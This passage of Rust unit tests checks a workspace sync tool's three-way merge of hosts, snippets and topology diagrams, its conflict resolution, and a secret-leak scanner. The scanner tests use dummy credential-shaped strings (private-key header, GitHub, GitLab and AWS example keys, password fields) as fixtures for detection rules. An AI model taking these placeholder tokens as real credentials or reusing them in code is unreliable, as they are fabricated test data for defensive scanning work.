        let outcome = merge_3way(Some(&base), &local, &remote);
        assert!(outcome.conflicts.is_empty());
        assert!(outcome.summary.auto_merged >= 1);
        assert!(outcome.has_local_changes_to_push);
        let merged = outcome.merged.machines.get("custom:1").unwrap();
        assert_eq!(merged.tags, vec!["prod".to_string(), "web".to_string()]);
        assert_eq!(merged.remark, "Updated by teammate");
    }

    #[test]
    fn three_way_merge_detects_same_field_and_edit_delete_conflicts() {
        let meta = sample_meta("team-prod");
        let h1 = sample_host("custom:1", "team-prod");
        let h2 = sample_host("custom:2", "team-prod");
        let base = extract_workspace_snapshot(&meta, &[h1.clone(), h2.clone()], &ResourcesStoreData::default());

        let mut local_h1 = h1.clone();
        local_h1.hostname = "10.0.1.50".into();
        let mut local_h2 = h2.clone();
        local_h2.remark = "Kept locally".into();
        let local = extract_workspace_snapshot(&meta, &[local_h1, local_h2], &ResourcesStoreData::default());

        let mut remote_h1 = h1;
        remote_h1.hostname = "10.0.1.99".into();
        // h2 deleted on remote
        let remote = extract_workspace_snapshot(&meta, &[remote_h1], &ResourcesStoreData::default());

        let outcome = merge_3way(Some(&base), &local, &remote);
        assert_eq!(outcome.conflicts.len(), 2);
        let c_field = outcome
            .conflicts
            .iter()
            .find(|c| c.kind == SyncConflictKind::MachineField)
            .unwrap();
        assert_eq!(c_field.field.as_deref(), Some("hostname"));
        let c_del = outcome
            .conflicts
            .iter()
            .find(|c| c.kind == SyncConflictKind::MachineDelete)
            .unwrap();
        assert_eq!(c_del.entity_id, "custom:2");

        let resolved = apply_conflict_resolutions(
            Some(&base),
            &local,
            &remote,
            &[
                SyncConflictResolution {
                    conflict_id: c_field.id.clone(),
                    choice: SyncConflictResolutionChoice::KeepLocal,
                },
                SyncConflictResolution {
                    conflict_id: c_del.id.clone(),
                    choice: SyncConflictResolutionChoice::TakeRemote,
                },
            ],
        )
        .unwrap();
        assert!(resolved.conflicts.is_empty());
        assert_eq!(
            resolved.merged.machines.get("custom:1").unwrap().hostname,
            "10.0.1.50"
        );
        assert!(!resolved.merged.machines.contains_key("custom:2"));
    }

    #[test]
    fn topology_sync_round_trip_legacy_and_extended_and_secret_scan() {
        use crate::resources::{TopologyEdge, TopologyMetadataValue, TopologyNode};

        let meta = sample_meta("team-topo");
        let mut res = ResourcesStoreData::default();
        let mut metadata = std::collections::BTreeMap::new();
        metadata.insert("image".into(), TopologyMetadataValue::Single("nginx:1.25".into()));
        metadata.insert(
            "evidence".into(),
            TopologyMetadataValue::List(vec!["nginx:api.example.com".into()]),
        );
        res.topologies.push(TopologyDiagram {
            id: "topo:ext".into(),
            name: "Extended".into(),
            category: Some("RR88".into()),
            note: Some("Architecture notes".into()),
            tags: Some(vec!["prod".into()]),
            groups: vec![TopologyGroup {
                id: "g1".into(),
                title: "VPS-1".into(),
                subtitle: Some("8vCPU · 16GB".into()),
                host_id: Some("custom:1".into()),
                kind: Some("vps".into()),
                border_style: Some("solid".into()),
                note: Some("Cluster note".into()),
                color: "#38bdf8".into(),
                x: 0.0,
                y: 0.0,
                width: 400.0,
                height: 300.0,
            }],
            nodes: vec![TopologyNode {
                id: "n1".into(),
                kind: "process".into(),
                label: "api".into(),
                runtime: Some("docker".into()),
                role: Some("be".into()),
                env: Some("prod".into()),
                ports: Some(vec![8080]),
                domains: Some(vec!["api.example.com".into()]),
                note: Some("API note".into()),
                metadata: Some(metadata),
                group_id: Some("g1".into()),
                ..Default::default()
            }],
            edges: vec![TopologyEdge {
                id: "e1".into(),
                source_node_id: "n1".into(),
                target_node_id: "n2".into(),
                label: "https".into(),
                direction: "forward".into(),
                style: "solid".into(),
                color: "#38bdf8".into(),
                routing: "curved".into(),
                protocol: Some("https".into()),
                port: Some(443),
                note: Some("TLS".into()),
                evidence: Some(vec!["ss:est".into()]),
                ..Default::default()
            }],
            show_auto_routes: true,
            workspace_id: "team-topo".into(),
            ..Default::default()
        });

        let snap = extract_workspace_snapshot(&meta, &[], &res);
        let mut files = snapshot_to_files(&snap).unwrap();
        // Inject a legacy topology file without any new optional fields.
        files.insert(
            "topologies/topo__legacy.json".into(),
            r#"{"id":"topo:legacy","name":"Legacy","description":"","nodes":[],"groups":[],"edges":[],"showAutoRoutes":true,"createdDate":1,"updatedDate":1,"workspaceId":"team-topo"}"#.into(),
        );

        let parsed = files_to_snapshot(&files, &meta).unwrap();
        assert!(parsed.topologies.contains_key("topo:legacy"));
        let ext = parsed.topologies.get("topo:ext").unwrap();
        assert_eq!(ext.category.as_deref(), Some("RR88"));
        assert_eq!(ext.nodes[0].runtime.as_deref(), Some("docker"));
        assert_eq!(ext.edges[0].port, Some(443));

        // Secret guard catches secrets accidentally written into topology note/metadata.
        let mut secret_files = BTreeMap::new();
        secret_files.insert(
            "topologies/topo__leak.json".into(),
            r#"{"id":"topo:leak","note":"password=SuperSecret1234"}"#.into(),
        );
        let findings = scan_files_for_secrets(&secret_files, &[]);
        assert!(!findings.is_empty(), "expected secret guard to flag topology note");
    }

    #[test]
    fn three_way_merge_keep_both_copy_clones_topology_snippet_layout() {
        let meta = sample_meta("team-prod");
        let mut base_res = ResourcesStoreData::default();
        base_res.snippets.push(SnippetItem {
            id: "snip:1".into(),
            name: "Check".into(),
            remark: String::new(),
            code: "echo base".into(),
            package_id: None,
            created_date: 1,
            workspace_id: "team-prod".into(),
        });
        let base = extract_workspace_snapshot(&meta, &[], &base_res);

        let mut local_res = base_res.clone();
        local_res.snippets[0].code = "echo local".into();
        let local = extract_workspace_snapshot(&meta, &[], &local_res);

        let mut remote_res = base_res;
        remote_res.snippets[0].code = "echo remote".into();
        let remote = extract_workspace_snapshot(&meta, &[], &remote_res);

        let outcome = merge_3way(Some(&base), &local, &remote);
        assert_eq!(outcome.conflicts.len(), 1);
        assert!(outcome.conflicts[0].allow_keep_both_copy);

        let resolved = apply_conflict_resolutions(
            Some(&base),
            &local,
            &remote,
            &[SyncConflictResolution {
                conflict_id: outcome.conflicts[0].id.clone(),
                choice: SyncConflictResolutionChoice::KeepBothCopy,
            }],
        )
        .unwrap();
        assert!(resolved.conflicts.is_empty());
        assert_eq!(resolved.merged.snippets.len(), 2);
        assert_eq!(resolved.merged.snippets.get("snip:1").unwrap().code, "echo remote");
        assert!(resolved
            .merged
            .snippets
            .values()
            .any(|s| s.id != "snip:1" && s.code == "echo local"));
    }

    #[test]
    fn three_way_merge_workspace_manifest_collections_by_id() {
        let meta = sample_meta("team-prod");
        let mut base_res = ResourcesStoreData::default();
        base_res.groups.push(MachineGroup {
            id: "grp:1".into(),
            name: "Prod".into(),
            remark: String::new(),
            created_date: 1,
            workspace_id: "team-prod".into(),
        });
        let base = extract_workspace_snapshot(&meta, &[], &base_res);

        let mut local_res = base_res.clone();
        local_res.groups.push(MachineGroup {
            id: "grp:local".into(),
            name: "LocalOnly".into(),
            remark: String::new(),
            created_date: 2,
            workspace_id: "team-prod".into(),
        });
        let local = extract_workspace_snapshot(&meta, &[], &local_res);

        let mut remote_res = base_res;
        remote_res.groups.push(MachineGroup {
            id: "grp:remote".into(),
            name: "RemoteAdded".into(),
            remark: String::new(),
            created_date: 2,
            workspace_id: "team-prod".into(),
        });
        let remote = extract_workspace_snapshot(&meta, &[], &remote_res);

        let outcome = merge_3way(Some(&base), &local, &remote);
        assert!(outcome.conflicts.is_empty());
        assert_eq!(outcome.merged.manifest.groups.len(), 3);
    }

    #[test]
    fn secret_guard_catches_all_patterns_and_respects_overrides() {
        let mut files = BTreeMap::new();
        files.insert(
            "machines/custom__1.md".into(),
            [
                "-----BEGIN OPENSSH PRIVATE KEY-----",
                "ghp_1234567890abcdefghij123456",
                "github_pat_1234567890_abcdefghij12345678",
                "glpat-1234567890abcdefghij",
                "AKIAIOSFODNN7EXAMPLE",
                "sk-1234567890abcdefghijkl",
                "password=supersecretvalue",
                "api_key: \"abcd123456\"",
            ]
            .join("\n"),
        );
        // Normal canonical JSON must NOT trigger false positives
        files.insert(
            "machines/custom__2.json".into(),
            "{\n  \"alias\": \"web-1\",\n  \"hostname\": \"10.0.0.1\",\n  \"id\": \"custom:2\"\n}\n".into(),
        );

        let findings = scan_files_for_secrets(&files, &[]);
        let rules: BTreeSet<&str> = findings.iter().map(|f| f.rule_id.as_str()).collect();
        assert!(rules.contains("private_key_pem"), "missing pem: {rules:?}");
        assert!(rules.contains("github_pat"), "missing github pat: {rules:?}");
        assert!(rules.contains("gitlab_pat"), "missing gitlab pat: {rules:?}");
        assert!(rules.contains("aws_access_key"), "missing aws key: {rules:?}");
        assert!(rules.contains("sk_api_key"), "missing sk key: {rules:?}");
        assert!(rules.contains("kv_secret"), "missing kv secret: {rules:?}");
        for f in &findings {
            assert!(!f.masked_preview.contains("supersecretvalue"));
            assert!(!f.masked_preview.contains("1234567890abcdefghij123456"));
            assert_eq!(f.file, "machines/custom__1.md");
        }

        let first_id = findings[0].id.clone();
        let filtered = scan_files_for_secrets(&files, &[first_id.clone()]);
        assert_eq!(filtered.len(), findings.len() - 1);
        assert!(filtered.iter().all(|f| f.id != first_id));
    }

    #[test]
    fn compute_workspace_sync_status_ignores_local_only_edits_and_counts_shared_diffs() {
        let meta = sample_meta("team-prod");
        let h1 = sample_host("custom:1", "team-prod");
        let base =
            extract_workspace_snapshot(&meta, &[h1.clone()], &ResourcesStoreData::default());

        let clean = compute_workspace_sync_status(
            &meta,
            &[h1.clone()],
            &ResourcesStoreData::default(),
            Some(&base),
        )
        .unwrap();
        assert_eq!(clean.pending_changes, 0);

        // Changing ONLY local-only fields must NOT mark workspace as dirty
        let mut local_only_edited = h1.clone();
        local_only_edited.user = "other-local-user".into();
        local_only_edited.startup_command = "ls -la".into();
        local_only_edited.show_status = true;
        let still_clean = compute_workspace_sync_status(
            &meta,
            &[local_only_edited],
            &ResourcesStoreData::default(),
            Some(&base),
        )
        .unwrap();
        assert_eq!(still_clean.pending_changes, 0);
        assert_eq!(still_clean.local_hash, clean.local_hash);

        // Changing shared fields MUST count pending changes and change hash
        let mut shared_edited = h1;
        shared_edited.remark = "Updated remark".into();
        shared_edited.note = "New note content".into();
        let dirty = compute_workspace_sync_status(
            &meta,
            &[shared_edited.clone()],
            &ResourcesStoreData::default(),
            Some(&base),
        )
        .unwrap();
        assert_eq!(dirty.pending_changes, 2); // machine json + machine md
        assert_ne!(dirty.local_hash, clean.local_hash);

        // Updating base clears pending count
        let next_base =
            extract_workspace_snapshot(&meta, &[shared_edited.clone()], &ResourcesStoreData::default());
        let after_sync = compute_workspace_sync_status(
            &meta,
            &[shared_edited],
            &ResourcesStoreData::default(),
            Some(&next_base),
        )
        .unwrap();
        assert_eq!(after_sync.pending_changes, 0);
    }
}
